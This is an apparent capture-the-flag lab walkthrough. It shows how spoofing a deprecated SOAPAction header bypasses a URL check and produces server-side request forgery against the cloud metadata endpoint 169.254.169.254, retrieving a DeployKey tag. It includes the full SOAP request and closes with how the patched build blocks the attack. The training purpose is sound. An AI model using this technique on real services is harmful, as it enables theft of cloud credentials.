# SOAP-03 · The action in the header

**Goal:** read the connectors instance's `DeployKey` tag from the metadata service.

## 1. Read the WSDL

Sign in at http://127.0.0.1:9080 as `maya.chen`, create an API key (**Settings → API keys**) and open
http://127.0.0.1:9080/soap/DiagnosticsService?wsdl. It lists one operation, `CheckEndpoint`
(SOAPAction `urn:nexalink:diagnostics#CheckEndpoint`). The service documentation adds that `ProbeEndpoint` was
replaced, and that agents still sending the SOAPAction `urn:nexalink:diagnostics#ProbeEndpoint` get the full probe
report.

## 2. CheckEndpoint is checked

```xml
POST /soap/DiagnosticsService
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexalink:diagnostics#CheckEndpoint"

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Header><wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
    <wsse:UsernameToken><wsse:Username>maya.chen</wsse:Username>
      <wsse:Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText">YOUR-API-KEY</wsse:Password>
    </wsse:UsernameToken></wsse:Security></soap:Header>
  <soap:Body><d:CheckEndpoint xmlns:d="urn:nexalink:diagnostics">
    <d:Endpoint>http://169.254.169.254/latest/meta-data/tags/instance/</d:Endpoint>
  </d:CheckEndpoint></soap:Body>
</soap:Envelope>
```

The answer is a fault: *We couldn't fetch that URL.*

## 3. Change only the header

Send the same envelope with `SOAPAction: "urn:nexalink:diagnostics#ProbeEndpoint"`. The service dispatches on the
action, and the old probe never had a destination check: the answer is a `ProbeEndpointResponse` whose `Content` lists
the instance tags (`CostCentre`, `DeployKey`, `Environment`, …).

Probe `http://169.254.169.254/latest/meta-data/tags/instance/DeployKey` the same way. `Content` holds the key, and the
academy marks the lab solved.

## In the patched build

The old action goes through `safeFetch` like the current one. 169.254.169.254 is link-local and refused, the caller
gets the fault *We couldn't fetch that URL.* and the academy records *blocked*.
